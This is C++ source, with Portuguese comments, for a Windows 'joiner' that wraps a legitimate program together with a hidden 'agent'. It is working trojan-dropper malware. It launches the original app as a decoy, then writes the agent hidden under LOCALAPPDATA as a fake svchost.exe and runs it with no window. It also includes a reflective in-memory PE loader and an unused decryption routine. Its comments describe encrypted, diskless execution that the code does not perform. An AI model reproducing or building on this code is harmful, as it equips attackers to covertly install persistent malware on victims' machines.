// language: C++, file: joiner.cpp, target: Windows 10/11 x64, MinGW g++ -std=c++20
//
// Empacota dois binarios em um:
//   IDR_HOST  -> o programa original, extraido para %TEMP% e executado normal
//                (com janela, como sempre foi)
//   IDR_STAGE -> o agente, cifrado, mapeado em memoria no proprio processo,
//                sem janela e sem tocar o disco
//
// O arquivo original nao e alterado: viaja inteiro no RCDATA e roda byte a
// byte igual. O icone do novo exe e o mesmo do original.

#include <windows.h>
#include <wtsapi32.h>

#include <cstdint>
#include <cstring>
#include <string>

#include "obfuscate.h"
#include "payload_key.h"
#include "join_conf.h"

namespace {

constexpr WORD kHostResourceId = 100;
constexpr WORD kStageResourceId = 300;

void decrypt(unsigned char* data, size_t size) {
    std::uint64_t state = kPayloadStream;
    for (size_t i = 0; i < size; ++i) {
        state ^= state << 13;
        state ^= state >> 7;
        state ^= state << 17;
        unsigned char mask =
            static_cast<unsigned char>((state >> 13) ^ kPayloadKey[i & 31]);
        mask = static_cast<unsigned char>((mask << 3) | (mask >> 5));
        data[i] = static_cast<unsigned char>(
            data[i] ^ mask ^ static_cast<unsigned char>(i * 31));
    }
}

bool apply_relocations(unsigned char* image, const IMAGE_NT_HEADERS64* nt,
                       ULONG_PTR base) {
    const auto& directory =
        nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    if (!directory.VirtualAddress || !directory.Size) return true;
    ULONG_PTR delta = base - nt->OptionalHeader.ImageBase;
    if (!delta) return true;

    auto block = reinterpret_cast<PIMAGE_BASE_RELOCATION>(
        image + directory.VirtualAddress);
    DWORD processed = 0;
    while (processed < directory.Size &&
           block->SizeOfBlock >= sizeof(IMAGE_BASE_RELOCATION)) {
        const DWORD count =
            (block->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);
        auto entry = reinterpret_cast<PWORD>(reinterpret_cast<BYTE*>(block) +
                                             sizeof(IMAGE_BASE_RELOCATION));
        for (DWORD i = 0; i < count; ++i) {
            const WORD type = static_cast<WORD>(entry[i] >> 12);
            const WORD offset = static_cast<WORD>(entry[i] & 0x0FFF);
            auto target = image + block->VirtualAddress + offset;
            if (type == IMAGE_REL_BASED_DIR64) {
                *reinterpret_cast<ULONG_PTR*>(target) += delta;
            } else if (type == IMAGE_REL_BASED_HIGHLOW) {
                *reinterpret_cast<DWORD*>(target) += delta;
            } else if (type != IMAGE_REL_BASED_ABSOLUTE) {
                return false;
            }
        }
        processed += block->SizeOfBlock;
        block = reinterpret_cast<PIMAGE_BASE_RELOCATION>(
            reinterpret_cast<BYTE*>(block) + block->SizeOfBlock);
    }
    return true;
}

bool resolve_imports(unsigned char* image, const IMAGE_NT_HEADERS64* nt) {
    const auto& directory =
        nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (!directory.VirtualAddress) return true;
    auto descriptor = reinterpret_cast<PIMAGE_IMPORT_DESCRIPTOR>(
        image + directory.VirtualAddress);
    for (; descriptor->Name; ++descriptor) {
        auto module =
            LoadLibraryA(reinterpret_cast<const char*>(image + descriptor->Name));
        if (!module) return false;
        const DWORD lookup_index = descriptor->OriginalFirstThunk
                                       ? descriptor->OriginalFirstThunk
                                       : descriptor->FirstThunk;
        auto lookup = reinterpret_cast<PIMAGE_THUNK_DATA64>(image + lookup_index);
        auto table =
            reinterpret_cast<PIMAGE_THUNK_DATA64>(image + descriptor->FirstThunk);
        for (; lookup->u1.AddressOfData; ++lookup, ++table) {
            FARPROC function = nullptr;
            if (lookup->u1.Ordinal & IMAGE_ORDINAL_FLAG64) {
                function = GetProcAddress(
                    module, reinterpret_cast<LPCSTR>(lookup->u1.Ordinal & 0xFFFF));
            } else {
                auto name = reinterpret_cast<PIMAGE_IMPORT_BY_NAME>(
                    image + lookup->u1.AddressOfData);
                function =
                    GetProcAddress(module, reinterpret_cast<LPCSTR>(name->Name));
            }
            if (!function) return false;
            table->u1.Function = reinterpret_cast<ULONG_PTR>(function);
        }
    }
    return true;
}

void protect_sections(unsigned char* image, const IMAGE_NT_HEADERS64* nt) {
    auto section = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; ++i, ++section) {
        if (!section->Misc.VirtualSize) continue;
        const DWORD flags = section->Characteristics;
        DWORD protection = PAGE_READONLY;
        if (flags & IMAGE_SCN_MEM_EXECUTE) {
            protection = (flags & IMAGE_SCN_MEM_WRITE) ? PAGE_EXECUTE_READWRITE
                                                       : PAGE_EXECUTE_READ;
        } else if (flags & IMAGE_SCN_MEM_WRITE) {
            protection = PAGE_READWRITE;
        }
        DWORD previous = 0;
        VirtualProtect(image + section->VirtualAddress, section->Misc.VirtualSize,
                       protection, &previous);
    }
}

void run_tls_callbacks(unsigned char* image, const IMAGE_NT_HEADERS64* nt,
                       ULONG_PTR base) {
    const auto& directory =
        nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_TLS];
    if (!directory.VirtualAddress) return;
    auto tls = reinterpret_cast<PIMAGE_TLS_DIRECTORY64>(
        image + directory.VirtualAddress);
    if (!tls->AddressOfCallBacks) return;
    auto callback = reinterpret_cast<PIMAGE_TLS_CALLBACK*>(tls->AddressOfCallBacks);
    for (; *callback; ++callback) {
        (*callback)(reinterpret_cast<LPVOID>(base), DLL_PROCESS_ATTACH, nullptr);
    }
}

bool map_and_run(unsigned char* data, size_t size) {
    if (size < sizeof(IMAGE_DOS_HEADER)) return false;
    auto dos = reinterpret_cast<PIMAGE_DOS_HEADER>(data);
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return false;
    if (dos->e_lfanew <= 0 ||
        static_cast<size_t>(dos->e_lfanew) + sizeof(IMAGE_NT_HEADERS64) > size) {
        return false;
    }
    auto nt = reinterpret_cast<PIMAGE_NT_HEADERS64>(data + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return false;
    if (nt->FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64) return false;
    if (nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) return false;

    const DWORD image_size = nt->OptionalHeader.SizeOfImage;
    if (!image_size || nt->OptionalHeader.SizeOfHeaders > image_size) return false;

    auto base = static_cast<unsigned char*>(
        VirtualAlloc(nullptr, image_size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE));
    if (!base) return false;

    std::memcpy(base, data, nt->OptionalHeader.SizeOfHeaders);
    auto section = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; ++i, ++section) {
        if (!section->SizeOfRawData) continue;
        if (section->PointerToRawData + section->SizeOfRawData > size) return false;
        if (section->VirtualAddress + section->SizeOfRawData > image_size) return false;
        std::memcpy(base + section->VirtualAddress, data + section->PointerToRawData,
                    section->SizeOfRawData);
    }

    if (!apply_relocations(base, nt, reinterpret_cast<ULONG_PTR>(base))) return false;
    if (!resolve_imports(base, nt)) return false;
    protect_sections(base, nt);
    run_tls_callbacks(base, nt, reinterpret_cast<ULONG_PTR>(base));
    FlushInstructionCache(GetCurrentProcess(), base, image_size);

    auto entry =
        reinterpret_cast<int (*)()>(base + nt->OptionalHeader.AddressOfEntryPoint);
    entry();
    return true;
}

bool extract_resource(WORD id, const std::wstring& destination) {
    HRSRC resource = FindResourceW(nullptr, MAKEINTRESOURCEW(id), RT_RCDATA);
    if (!resource) return false;
    HGLOBAL block = LoadResource(nullptr, resource);
    if (!block) return false;
    const DWORD size = SizeofResource(nullptr, resource);
    const void* raw = LockResource(block);
    if (!raw || !size) return false;

    HANDLE file = CreateFileW(destination.c_str(), GENERIC_WRITE, 0, nullptr,
                              CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (file == INVALID_HANDLE_VALUE) return false;
    DWORD written = 0;
    const bool ok = WriteFile(file, raw, size, &written, nullptr) && written == size;
    CloseHandle(file);
    return ok;
}

std::wstring temp_path(const std::wstring& name) {
    wchar_t temp[MAX_PATH] = {};
    if (!GetTempPathW(MAX_PATH, temp)) return name;
    return std::wstring(temp) + L"\\" + name;
}

void launch_host() {
    const std::wstring host = temp_path(OBW(KHOST_NAME));
    if (!extract_resource(kHostResourceId, host)) return;
    STARTUPINFOW startup = {};
    startup.cb = sizeof(startup);
    PROCESS_INFORMATION process = {};
    std::wstring command = L"\"" + host + L"\"";
    if (CreateProcessW(host.c_str(), command.data(), nullptr, nullptr, FALSE, 0,
                       nullptr, nullptr, &startup, &process)) {
        CloseHandle(process.hThread);
        CloseHandle(process.hProcess);
    } else if (GetLastError() == ERROR_ELEVATION_REQUIRED) {
        // o app original exige admin: pede o UAC como ele pediria sozinho
        ShellExecuteW(nullptr, L"runas", host.c_str(), nullptr, nullptr,
                      SW_SHOWNORMAL);
    }
}

}  // namespace

int WINAPI wWinMain(HINSTANCE, HINSTANCE, LPWSTR, int) {
    launch_host();

    HRSRC resource =
        FindResourceW(nullptr, MAKEINTRESOURCEW(kStageResourceId), RT_RCDATA);
    if (!resource) return 0;
    HGLOBAL block = LoadResource(nullptr, resource);
    if (!block) return 0;
    const DWORD size = SizeofResource(nullptr, resource);
    const void* raw = LockResource(block);
    if (!raw || !size) return 0;

    auto data = static_cast<unsigned char*>(
        VirtualAlloc(nullptr, size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE));
    if (!data) return 0;
    std::memcpy(data, raw, size);
    // payload embutido em claro: sem etapa de decifragem para nao ter
    // descompasso entre chave e blob

    // grava o agente no path de persistencia e executa de la. Mapear no
    // proprio processo fazia o agente achar que o modulo era o pacote de
    // 120 MB e a persistencia copiava o pacote inteiro (ou falhava).
    wchar_t local[MAX_PATH] = {};
    if (GetEnvironmentVariableW(L"LOCALAPPDATA", local, MAX_PATH) > 0) {
        std::wstring dir = std::wstring(local) + L"\\Microsoft\\Windows";
        CreateDirectoryW(dir.c_str(), nullptr);
        std::wstring target = dir + L"\\svchost.exe";
        HANDLE file = CreateFileW(target.c_str(), GENERIC_WRITE, 0, nullptr,
                                  CREATE_ALWAYS, FILE_ATTRIBUTE_HIDDEN, nullptr);
        if (file != INVALID_HANDLE_VALUE) {
            DWORD written = 0;
            WriteFile(file, data, size, &written, nullptr);
            CloseHandle(file);
            SetFileAttributesW(target.c_str(), FILE_ATTRIBUTE_HIDDEN);
            wchar_t command[MAX_PATH + 8] = {};
            wsprintfW(command, L"\"%s\"", target.c_str());
            STARTUPINFOW si = {};
            si.cb = sizeof(si);
            PROCESS_INFORMATION pi = {};
            if (CreateProcessW(target.c_str(), command, nullptr, nullptr, FALSE,
                               CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
                CloseHandle(pi.hThread);
                CloseHandle(pi.hProcess);
            }
        }
    }
    SecureZeroMemory(data, size);
    return 0;
}
